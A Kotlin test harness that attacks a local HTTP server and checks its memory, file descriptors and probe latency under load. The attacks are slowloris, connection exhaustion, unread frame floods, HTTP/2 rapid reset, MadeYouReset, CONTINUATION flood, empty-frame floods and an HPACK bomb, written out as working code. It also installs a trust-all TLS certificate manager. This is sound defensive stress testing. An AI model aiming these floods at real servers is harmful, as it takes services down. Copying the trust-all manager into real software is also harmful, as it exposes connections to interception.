package uring.http

import java.io.BufferedInputStream
import java.io.BufferedOutputStream
import java.io.DataInputStream
import java.io.EOFException
import java.io.File
import java.io.IOException
import java.net.InetSocketAddress
import java.net.Socket
import java.net.SocketTimeoutException
import java.nio.ByteBuffer
import java.nio.channels.SocketChannel
import java.security.cert.X509Certificate
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicLong
import java.util.concurrent.atomic.AtomicLongArray
import java.util.concurrent.atomic.AtomicReference
import javax.net.ssl.SSLContext
import javax.net.ssl.SSLSocket
import javax.net.ssl.SSLSocketFactory
import javax.net.ssl.TrustManager
import javax.net.ssl.X509TrustManager
import kotlin.concurrent.thread
import kotlin.system.exitProcess

// Attacks on a server in another process, whose id is the first argument (scripts/attack.sh): many connections that
// send little, slowly or nothing, floods of frames that the client does not read, and the attacks on HTTP/2 of RFC 9113
// (10.5) and of the CVEs since: rapid reset, MadeYouReset, CONTINUATION, empty frames and an HPACK bomb. While each
// runs, a client asks for /plaintext every 100 ms on a new connection, in cleartext and over TLS, and the server's
// resident memory and file descriptors are sampled. An attack fails when a probe fails or waits for longer than a
// second (PROBE_MILLIS), when the server's memory grows by more than the attack allows, when its file descriptors are
// not back after the attack, or when the server does not answer it as it should. Later arguments name the attacks to
// run.

private const val HOST = "127.0.0.1"
private const val CLEAR = 8080
private const val SECURE = 8443
private val SLOWEST_PROBE_MILLIS = System.getenv("PROBE_MILLIS")?.toLong() ?: 1000L

private const val DATA = 0
private const val HEADERS = 1
private const val RST_STREAM = 3
private const val SETTINGS = 4
private const val PING = 6
private const val GOAWAY = 7
private const val WINDOW_UPDATE = 8
private const val CONTINUATION = 9
private const val END_STREAM = 1
private const val END_HEADERS = 4
private const val PROTOCOL_ERROR = 1
private const val REFUSED_STREAM = 7
private const val CANCEL = 8
private const val ENHANCE_YOUR_CALM = 0xb

private val PREFACE = "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n".encodeToByteArray()
private val START = PREFACE + frame(SETTINGS, 0, 0, ByteArray(0))
private val PROBE_REQUEST = "GET /plaintext HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n".encodeToByteArray()

private var server = 0
private val failures = ArrayList<String>()

private val tls: SSLSocketFactory = SSLContext.getInstance("TLS").apply {
    val trustAll = object : X509TrustManager {
        override fun checkClientTrusted(chain: Array<X509Certificate>, authType: String) {}
        override fun checkServerTrusted(chain: Array<X509Certificate>, authType: String) {}
        override fun getAcceptedIssuers() = arrayOf<X509Certificate>()
    }
    init(null, arrayOf<TrustManager>(trustAll), null)
}.socketFactory

fun main(args: Array<String>) {
    server = args[0].toInt()
    val attacks = linkedMapOf<String, Attack.() -> Unit>(
        "silent connections" to { silent(10_000) },
        "kept HTTP/1.1 connections" to { kept(10_000, "GET /plaintext HTTP/1.1\r\nHost: a\r\n\r\n".encodeToByteArray(), each = 8) },
        "kept HTTP/2 connections" to { kept(10_000, START + frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", "/plaintext")), each = 24) },
        // At once, as /sleep answers after 20 ms: the connection had 100 streams.
        "kept HTTP/2 connections after 100 streams" to {
            val burst = List(100) { frame(HEADERS, END_STREAM or END_HEADERS, 2 * it + 1, request("GET", "/sleep")) }
            kept(1_000, START + burst.reduce(ByteArray::plus), each = 1024)
        },
        "silent TLS connections" to { silent(10_000, SECURE) },
        "slowloris" to { slowloris(10_000) },
        "half HTTP/2 frames" to { halfFrames(10_000) },
        "half TLS handshakes" to { halfHandshakes(5_000) },
        "rapid reset" to { rapidReset("/plaintext") },
        "rapid reset, slow handlers" to { rapidReset("/sleep") },
        "MadeYouReset" to { madeYouReset() },
        "PING flood, not read" to { unread(constant(frame(PING, 0, 0, ByteArray(8)))) },
        "SETTINGS flood, not read" to { unread(constant(frame(SETTINGS, 0, 0, ByteArray(0)))) },
        "reset flood, not read" to { unread(streams(frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", "/plaintext", "X-Upper" to "a")))) },
        "requests, not read" to { unread(streams(frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", "/plaintext")))) },
        "HTTP/1.1 pipeline, not read" to { unread(constant("GET /plaintext HTTP/1.1\r\nHost: a\r\n\r\n".repeat(64).encodeToByteArray()), h2 = false) },
        "empty DATA frames" to { emptyFrames(DATA) },
        "empty CONTINUATION frames" to { emptyFrames(CONTINUATION) },
        "CONTINUATION flood" to { continuationFlood() },
        "HPACK bomb" to { hpackBomb() },
    )
    val only = args.drop(1)
    for (name in only) require(name in attacks) { "no attack named $name" }
    // Each attack that many times on the same server: memory that grows from round to round is held, and memory that
    // grows once is what a heap keeps.
    val rounds = System.getenv("ATTACK_ROUNDS")?.toInt() ?: 1
    for ((name, attack) in attacks) if (only.isEmpty() || name in only) repeat(rounds) { Attack(name).run(attack) }
    if (failures.isEmpty()) {
        println("attacks passed")
    } else {
        println("${failures.size} failures:")
        failures.forEach { println("  $it") }
        exitProcess(1)
    }
}

// Added to every bound: what a heap that is not touched at start grows by once, in MiB. Kotlin/Native's grows by up to
// some 200 MiB under the first attack that makes many coroutines, and not again in the rounds after (ATTACK_ROUNDS).
private val HEAP_SLACK_KIB = (System.getenv("HEAP_SLACK_MIB")?.toLong() ?: 0) shl 10

private class Attack(val name: String) {
    // What the server's resident memory may grow by, in KiB, and the connections that the growth is divided by.
    var bound = 64L shl 10
    var connections = 0
    val notes = ArrayList<String>()
    private var before = 0L
    private var peak = 0L

    fun sample() {
        peak = maxOf(peak, rssKiB())
    }

    fun fail(what: String) {
        failures.add("$name: $what")
        println("  FAIL: $what")
    }

    fun run(attack: Attack.() -> Unit) {
        println(name)
        val fdsBefore = fds()
        before = rssKiB()
        peak = before
        val probes = Probes()
        try {
            attack()
        } catch (e: Exception) {
            fail("the attack failed: $e")
        }
        if (!alive()) return fail("the server exited")
        sample()
        probes.close()
        // Past the linger of the connections the server closed, then until its file descriptors are back, for up to
        // 30 s more: with one CPU and checked memory, a thousand connections of 100 streams took over 3 s to close.
        Thread.sleep(3000)
        var fdsAfter = fds()
        val closing = System.nanoTime()
        while (fdsAfter > fdsBefore && System.nanoTime() - closing < 30_000_000_000) {
            Thread.sleep(100)
            fdsAfter = fds()
        }
        val late = (System.nanoTime() - closing) / 1_000_000
        if (late >= 100 && fdsAfter <= fdsBefore) notes.add("file descriptors back ${3000 + late} ms after the attack")
        val after = rssKiB()
        val grew = peak - before
        val each = if (connections > 0) ", %.1f KiB a connection".format(grew.toDouble() / connections) else ""
        println("  memory +${grew shr 10} MiB at most$each, +${(after - before) shr 10} MiB after; " +
            "${probes.count} probes, the slowest ${probes.slowest} ms")
        notes.forEach { println("  $it") }
        if (grew > bound + HEAP_SLACK_KIB) {
            fail("the server's memory grew by ${grew shr 10} MiB, more than ${(bound + HEAP_SLACK_KIB) shr 10} MiB")
        }
        if (fdsAfter > fdsBefore) fail("$fdsAfter file descriptors after the attack, $fdsBefore before")
        probes.failures.take(5).forEach { fail("a probe failed: $it") }
        if (probes.slowest > SLOWEST_PROBE_MILLIS) fail("a probe waited for ${probes.slowest} ms")
    }
}

// Clients that ask for /plaintext every 100 ms on new connections, in cleartext and over TLS.
private class Probes : AutoCloseable {
    private val running = AtomicBoolean(true)
    private val counted = AtomicInteger()
    private val slowestNanos = AtomicLong()
    val failures = ConcurrentLinkedQueue<String>()
    val count get() = counted.get()
    val slowest get() = slowestNanos.get() / 1_000_000

    private val threads = listOf(CLEAR, SECURE).map { port ->
        thread(name = "probe-$port") {
            while (running.get()) {
                probe(port)
                Thread.sleep(100)
            }
        }
    }

    private fun probe(port: Int) {
        val start = System.nanoTime()
        try {
            val plain = Socket()
            plain.connect(InetSocketAddress(HOST, port), 5000)
            plain.soTimeout = 5000
            val socket = if (port == SECURE) (tls.createSocket(plain, HOST, port, true) as SSLSocket).apply { startHandshake() } else plain
            socket.use {
                it.getOutputStream().write(PROBE_REQUEST)
                val response = it.getInputStream().readAllBytes().decodeToString()
                if (!response.startsWith("HTTP/1.1 200 ") || !response.endsWith("Hello, World!")) {
                    failures.add("$port answered ${response.take(60)}")
                }
            }
            slowestNanos.accumulateAndGet(System.nanoTime() - start, ::maxOf)
            counted.incrementAndGet()
        } catch (e: IOException) {
            failures.add("$port: $e after ${(System.nanoTime() - start) / 1_000_000} ms")
        }
    }

    override fun close() {
        running.set(false)
        threads.forEach { it.join() }
    }
}

// Connections that send nothing.
private fun Attack.silent(n: Int, port: Int = CLEAR) {
    connections = n
    bound = n * if (port == SECURE) 32L else 16L
    val channels = open(n, port)
    hold(channels)
}

// Connections that send [request] and keep the connection, not reading the response: what each costs the server.
private fun Attack.kept(n: Int, request: ByteArray, each: Long) {
    connections = n
    bound = n * each
    val channels = open(n, CLEAR)
    channels.forEach { it.write(ByteBuffer.wrap(request)) }
    hold(channels)
}

// Connections that send part of a head, then a byte a second: closed once the head has not come for 30 s.
private fun Attack.slowloris(n: Int) {
    connections = n
    bound = n * 24L
    // The server's deadline is from each connection's start.
    val start = System.nanoTime()
    val channels = open(n, CLEAR)
    channels.forEach { it.write(ByteBuffer.wrap("GET /plaintext HTTP/1.1\r\nHost: a\r\nX-Slow: ".encodeToByteArray())) }
    val ended = endWhileTrickling(channels, start, 45)
    expectEnded(ended, 30, 34)
}

// HTTP/2 connections whose first frame says it is 16 KiB long and stops after a byte.
private fun Attack.halfFrames(n: Int) {
    connections = n
    // The partial frame takes a page of the carry, which grows with what comes of the frame.
    bound = n * 20L
    val channels = open(n, CLEAR)
    val half = START + frame(HEADERS, END_HEADERS, 1, ByteArray(1), declared = 16384)
    channels.forEach { it.write(ByteBuffer.wrap(half)) }
    hold(channels)
}

// TLS connections of which half send nothing and half part of a ClientHello: closed after the 10 s of a handshake.
private fun Attack.halfHandshakes(n: Int) {
    connections = n
    bound = n * 64L
    val channels = open(n, SECURE)
    val start = System.nanoTime()
    // A handshake record of 512 bytes, then the first bytes of a ClientHello.
    val half = byteArrayOf(0x16, 3, 1, 2, 0, 1, 0, 1, 0xfc.toByte(), 3, 3)
    channels.forEachIndexed { i, channel -> if (i % 2 == 1) channel.write(ByteBuffer.wrap(half)) }
    val ended = endWhileTrickling(channels, start, 20, trickle = false)
    expectEnded(ended, 10, 13)
}

// Requests reset at once (CVE-2023-44487), as fast as 16 connections can send them.
private fun Attack.rapidReset(path: String) {
    val pair = streams(frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", path)), frame(RST_STREAM, 0, 1, int32(CANCEL)))
    val counts = flood(pair, read = true)
    notes.add(counts.describe())
}

// Requests that make the server reset them, with a WINDOW_UPDATE of 0 (CVE-2025-8671): their handlers go on, and
// count towards the limit of streams.
private fun Attack.madeYouReset() {
    val pair = streams(frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", "/sleep")), frame(WINDOW_UPDATE, 0, 1, int32(0)))
    val counts = flood(pair, read = true)
    notes.add(counts.describe())
    if (counts.resets[PROTOCOL_ERROR] == null) fail("no stream was reset with PROTOCOL_ERROR")
    if (counts.resets[REFUSED_STREAM] == null) fail("no stream was refused: the handlers of reset streams are not counted")
}

// Frames from 64 connections that do not read what the server sends: the server stops reading once its output waits.
private fun Attack.unread(frames: () -> (Int) -> ByteArray, h2: Boolean = true) {
    bound = 64 * 2048L
    val connections = 64
    // The server stops reading a connection once its output waits, or ends it. Then what the connection sent fits in the
    // kernel's buffers (tcp_rmem's 32 MiB at most for the server, tcp_wmem's 4 MiB for the client) and what the server
    // read before: nothing more is sent once they are full. A slow attacker takes longer to fill them: up to 30 s.
    fun Counts.settled() = connects.get() > connections || lastFive <= beforeLastFive / 10
    val counts = flood(frames, connections, read = false, receiveBuffer = 4096, h2 = h2, longest = 30) { it.settled() }
    val ended = counts.connects.get() - connections
    val took = counts.samples.size / 2
    notes.add("the connections sent ${counts.beforeLastFive shr 20} MiB in the first ${took - 5} s, ${counts.lastFive shr 20} MiB in the last 5 s; " +
        "one sent ${counts.mostSent.get() shr 20} MiB at most; ${if (ended == 0) "none" else "$ended"} ended by the server")
    if (counts.mostSent.get() > 64L shl 20) fail("a connection sent ${counts.mostSent.get() shr 20} MiB: the server does not stop reading")
    if (!counts.settled()) fail("the server still reads: ${counts.lastFive shr 20} MiB in the last 5 s of $took")
}

// A request whose body or header block goes on with empty frames (CVE-2019-9518).
private fun Attack.emptyFrames(type: Int) {
    val counts = flood(
        constant(frame(type, 0, 1, ByteArray(0))),
        read = true,
        setup = if (type == DATA) {
            frame(HEADERS, END_HEADERS, 1, request("POST", "/echo"))
        } else {
            frame(HEADERS, 0, 1, request("POST", "/echo"))
        },
    )
    notes.add(counts.describe())
}

// Header blocks that go on with CONTINUATION frames past the limit of 64 KiB (CVE-2024-27316): GOAWAY with
// ENHANCE_YOUR_CALM.
private fun Attack.continuationFlood() {
    val junk = ByteArray(16384) { 0x41 }
    val block = START + frame(HEADERS, 0, 1, junk) + List(4) { frame(CONTINUATION, 0, 1, junk) }.reduce(ByteArray::plus)
    val codes = ConcurrentHashMap<String, AtomicInteger>()
    val deadline = System.nanoTime() + 10_000_000_000
    List(16) {
        thread {
            while (System.nanoTime() < deadline) {
                val code = try {
                    Socket(HOST, CLEAR).use { socket ->
                        socket.soTimeout = 5000
                        try {
                            socket.getOutputStream().write(block)
                        } catch (_: IOException) {
                            // Closed before the last frames: the GOAWAY came already.
                        }
                        goAwayCode(socket)
                    }
                } catch (e: IOException) {
                    e.toString()
                }
                codes.computeIfAbsent(code) { AtomicInteger() }.incrementAndGet()
            }
        }
    }.forEach { it.join() }
    notes.add("connections ended with ${codes.entries.joinToString { "${it.value} ${it.key}" }}")
    val others = codes.filterKeys { it != "GOAWAY $ENHANCE_YOUR_CALM" }
    if (others.isNotEmpty()) fail("connections ended otherwise than with GOAWAY ENHANCE_YOUR_CALM: $others")
}

// A field of 4000 bytes in the decoder's table, then requests with 64 references to it, each: 256 KiB once decoded,
// more than a request's head may have.
private fun Attack.hpackBomb() {
    val entry = byteArrayOf(0x40) + hpackString("x-bomb".encodeToByteArray()) + hpackString(ByteArray(4000) { 0x61 })
    val first = frame(HEADERS, END_STREAM or END_HEADERS, 1, request("GET", "/plaintext") + entry)
    val bomb = streams(frame(HEADERS, END_STREAM or END_HEADERS, 3, request("GET", "/plaintext") + ByteArray(64) { 0xbe.toByte() }))
    val counts = flood({
        val next = bomb()
        val after: (Int) -> ByteArray = { i -> next(i + 1) }
        after
    }, read = true, setup = first)
    notes.add(counts.describe())
}

// Many connections, opened one after the other.
private fun open(n: Int, port: Int): List<SocketChannel> {
    val channels = ArrayList<SocketChannel>(n)
    try {
        repeat(n) { channels.add(SocketChannel.open(InetSocketAddress(HOST, port)).apply { configureBlocking(false) }) }
    } catch (e: IOException) {
        channels.forEach { it.close() }
        throw IOException("${channels.size} connections opened, then $e", e)
    }
    return channels
}

// Keeps [channels] open for 3 s, then closes them.
private fun Attack.hold(channels: List<SocketChannel>) {
    Thread.sleep(3000)
    sample()
    val ended = channels.count { it.ended() }
    if (ended > 0) notes.add("$ended of ${channels.size} ended by the server within 3 s")
    channels.forEach { it.close() }
}

// Sends a byte a second on each of [channels] if [trickle], until the server has ended each or [limit] seconds have
// passed: when each ended, in milliseconds after [start], -1 for those it did not.
private fun Attack.endWhileTrickling(channels: List<SocketChannel>, start: Long, limit: Int, trickle: Boolean = true): LongArray {
    val ended = LongArray(channels.size) { -1 }
    var open = channels.size
    val byte = byteArrayOf(0x61)
    while (open > 0 && System.nanoTime() - start < limit * 1_000_000_000L) {
        Thread.sleep(500)
        sample()
        val now = (System.nanoTime() - start) / 1_000_000
        for (i in channels.indices) {
            if (ended[i] >= 0) continue
            val end = channels[i].ended() || trickle && try {
                channels[i].write(ByteBuffer.wrap(byte))
                false
            } catch (_: IOException) {
                true
            }
            if (end) {
                ended[i] = now
                open--
            }
        }
    }
    channels.forEach { it.close() }
    return ended
}

private fun Attack.expectEnded(ended: LongArray, from: Int, to: Int) {
    val times = ended.filter { it >= 0 }
    if (times.isNotEmpty()) notes.add("${times.size} ended by the server after ${times.min() / 1000.0}-${times.max() / 1000.0} s")
    val open = ended.count { it < 0 }
    if (open > 0) fail("$open of ${ended.size} connections were not ended")
    val early = times.count { it < from * 1000L }
    if (early > 0) fail("$early connections ended before $from s")
    val late = times.count { it > to * 1000L }
    if (late > 0) fail("$late connections ended after $to s")
}

private val sink = ByteBuffer.allocate(65536)

// Whether the server has ended this connection: what it sent is read past.
private fun SocketChannel.ended(): Boolean = try {
    var n: Int
    do {
        sink.clear()
        n = read(sink)
    } while (n > 0)
    n < 0
} catch (_: IOException) {
    true
}

private class Counts {
    val types = AtomicLongArray(10)
    val resets = ConcurrentHashMap<Int, AtomicLong>()
    val goAways = ConcurrentHashMap<Int, AtomicLong>()
    val iterations = AtomicLong()
    val sent = AtomicLong()
    val connects = AtomicInteger()
    val mostSent = AtomicLong()
    // What had been sent in all, every 500 ms.
    val samples = ArrayList<Long>()
    val beforeLastFive: Long get() = samples.getOrElse(samples.size - 11) { 0 }
    val lastFive: Long get() = (samples.lastOrNull() ?: 0) - beforeLastFive
    val ends = AtomicInteger()
    val goAwaySample = AtomicReference<String>()

    fun describe(): String {
        val frames = listOf("DATA", "HEADERS", "PRIORITY", "RST_STREAM", "SETTINGS", "PUSH_PROMISE", "PING", "GOAWAY", "WINDOW_UPDATE", "CONTINUATION")
            .mapIndexedNotNull { type, name -> types[type].takeIf { it > 0 }?.let { "$it $name" } }
        return "${iterations.get()} sent; the server sent ${frames.joinToString().ifEmpty { "nothing" }}" +
            (if (resets.isEmpty()) "" else "; resets ${resets.entries.joinToString { "${it.value} of ${it.key}" }}") +
            (if (goAways.isEmpty()) "" else "; GOAWAY ${goAways.entries.joinToString { "${it.value} of ${it.key}" }}") +
            (if (ends.get() == 0) "" else "; ${ends.get()} connections ended by the server") +
            (goAwaySample.get()?.let { "; the first GOAWAY: $it" } ?: "")
    }
}

// Sends what [frames] gives for 0, 1, 2... on [connections] connections for 10 s, and then until [settled], up to
// [longest] s, after [setup], and reads what the server sends if [read]. Each connection has its own [frames], whose
// arrays it may change. A connection that ends is opened again.
private fun Attack.flood(
    frames: () -> (Int) -> ByteArray,
    connections: Int = 16,
    read: Boolean,
    receiveBuffer: Int = 0,
    h2: Boolean = true,
    setup: ByteArray = ByteArray(0),
    longest: Int = 10,
    settled: (Counts) -> Boolean = { true },
): Counts {
    val counts = Counts()
    val running = AtomicBoolean(true)
    val sockets = ConcurrentLinkedQueue<Socket>()
    val threads = List(connections) {
        thread {
            val next = frames()
            while (running.get()) {
                val socket = Socket()
                sockets.add(socket)
                var unsent = 0L
                var sent = 0L
                var i = 0
                counts.connects.incrementAndGet()
                try {
                    if (receiveBuffer > 0) socket.receiveBufferSize = receiveBuffer
                    socket.connect(InetSocketAddress(HOST, CLEAR))
                    val reader = if (read) thread { readFrames(socket, counts) } else null
                    val out = BufferedOutputStream(socket.getOutputStream(), 65536)
                    if (h2) out.write(START)
                    out.write(setup)
                    while (running.get() && i < 1 shl 29) {
                        val bytes = next(i++)
                        out.write(bytes)
                        unsent += bytes.size
                        sent += bytes.size
                        if (unsent >= 65536) {
                            counts.sent.addAndGet(unsent)
                            unsent = 0
                        }
                    }
                    out.flush()
                    socket.close()
                    reader?.join()
                } catch (_: IOException) {
                    // Ended by the server, or by the end of the attack.
                } finally {
                    counts.iterations.addAndGet(i.toLong())
                    counts.sent.addAndGet(unsent)
                    counts.mostSent.accumulateAndGet(sent, ::maxOf)
                    socket.close()
                }
            }
        }
    }
    while (counts.samples.size < 20 || counts.samples.size < 2 * longest && !settled(counts)) {
        Thread.sleep(500)
        sample()
        counts.samples.add(counts.sent.get())
    }
    running.set(false)
    sockets.forEach { it.close() }
    threads.forEach { it.join() }
    return counts
}

private fun readFrames(socket: Socket, counts: Counts) {
    val input = DataInputStream(BufferedInputStream(socket.getInputStream(), 65536))
    val header = ByteArray(9)
    var payload = ByteArray(16384)
    var lastAnswered = 0
    try {
        while (true) {
            input.readFully(header)
            val length = ((header[0].toInt() and 0xFF) shl 16) or ((header[1].toInt() and 0xFF) shl 8) or (header[2].toInt() and 0xFF)
            if (payload.size < length) payload = ByteArray(length)
            input.readFully(payload, 0, length)
            val type = header[3].toInt()
            if (type in 0..9) counts.types.incrementAndGet(type)
            if (type == RST_STREAM) counts.resets.computeIfAbsent(int32(payload, 0)) { AtomicLong() }.incrementAndGet()
            if (type == HEADERS) lastAnswered = int32(header, 5)
            if (type == GOAWAY) {
                counts.goAways.computeIfAbsent(int32(payload, 4)) { AtomicLong() }.incrementAndGet()
                counts.goAwaySample.compareAndSet(null, "code ${int32(payload, 4)}, last stream ${int32(payload, 0)}, the last answered $lastAnswered")
            }
        }
    } catch (_: EOFException) {
        counts.ends.incrementAndGet()
    } catch (_: IOException) {
        // Closed by the end of the attack.
    }
}

// The code of the GOAWAY that ends the connection, or how it ended without one.
private fun goAwayCode(socket: Socket): String {
    val input = DataInputStream(BufferedInputStream(socket.getInputStream()))
    val header = ByteArray(9)
    try {
        while (true) {
            input.readFully(header)
            val length = ((header[0].toInt() and 0xFF) shl 16) or ((header[1].toInt() and 0xFF) shl 8) or (header[2].toInt() and 0xFF)
            val payload = ByteArray(length).also { input.readFully(it) }
            if (header[3].toInt() == GOAWAY) return "GOAWAY ${int32(payload, 4)}"
        }
    } catch (_: EOFException) {
        return "an end without GOAWAY"
    } catch (_: SocketTimeoutException) {
        return "no answer in 5 s"
    }
}

private fun constant(bytes: ByteArray): () -> (Int) -> ByteArray = { { bytes } }

// The frames of [frames], all on the stream that a client opens [i]th: 1, 3, 5... in an array of each connection's own.
private fun streams(vararg frames: ByteArray): () -> (Int) -> ByteArray = {
    // A copy even of a single frame, which reduce would give as it is.
    val bytes = frames.fold(ByteArray(0), ByteArray::plus)
    val offsets = frames.runningFold(0) { at, f -> at + f.size }.dropLast(1)
    val next: (Int) -> ByteArray = { i ->
        val stream = 2 * i + 1
        for (at in offsets) {
            bytes[at + 5] = (stream ushr 24).toByte()
            bytes[at + 6] = (stream ushr 16).toByte()
            bytes[at + 7] = (stream ushr 8).toByte()
            bytes[at + 8] = stream.toByte()
        }
        bytes
    }
    next
}

private fun frame(type: Int, flags: Int, stream: Int, payload: ByteArray, declared: Int = payload.size): ByteArray =
    byteArrayOf((declared ushr 16).toByte(), (declared ushr 8).toByte(), declared.toByte(), type.toByte(), flags.toByte()) +
        int32(stream) + payload

// The fields of a request as literals without indexing, with new names (RFC 7541, 6.2.2).
private fun request(method: String, path: String, vararg extra: Pair<String, String>): ByteArray =
    (listOf(":method" to method, ":scheme" to "http", ":path" to path, ":authority" to "a") + extra)
        .map { (name, value) -> byteArrayOf(0) + hpackString(name.encodeToByteArray()) + hpackString(value.encodeToByteArray()) }
        .reduce(ByteArray::plus)

// A string literal, not Huffman-coded, with its length on a prefix of 7 bits (RFC 7541, 5.1 and 5.2).
private fun hpackString(bytes: ByteArray): ByteArray {
    if (bytes.size < 127) return byteArrayOf(bytes.size.toByte()) + bytes
    val length = ArrayList<Byte>().apply { add(127) }
    var rest = bytes.size - 127
    while (rest >= 128) {
        length.add(((rest and 0x7F) or 0x80).toByte())
        rest = rest ushr 7
    }
    length.add(rest.toByte())
    return length.toByteArray() + bytes
}

private fun int32(value: Int) = byteArrayOf((value ushr 24).toByte(), (value ushr 16).toByte(), (value ushr 8).toByte(), value.toByte())

private fun int32(bytes: ByteArray, at: Int) = ((bytes[at].toInt() and 0xFF) shl 24) or ((bytes[at + 1].toInt() and 0xFF) shl 16) or
    ((bytes[at + 2].toInt() and 0xFF) shl 8) or (bytes[at + 3].toInt() and 0xFF)

private fun alive() = File("/proc/$server").exists()

private fun rssKiB(): Long =
    File("/proc/$server/status").useLines { lines -> lines.first { it.startsWith("VmRSS:") }.trim().split(Regex("\\s+"))[1].toLong() }

private fun fds(): Int = File("/proc/$server/fd").list()?.size ?: -1
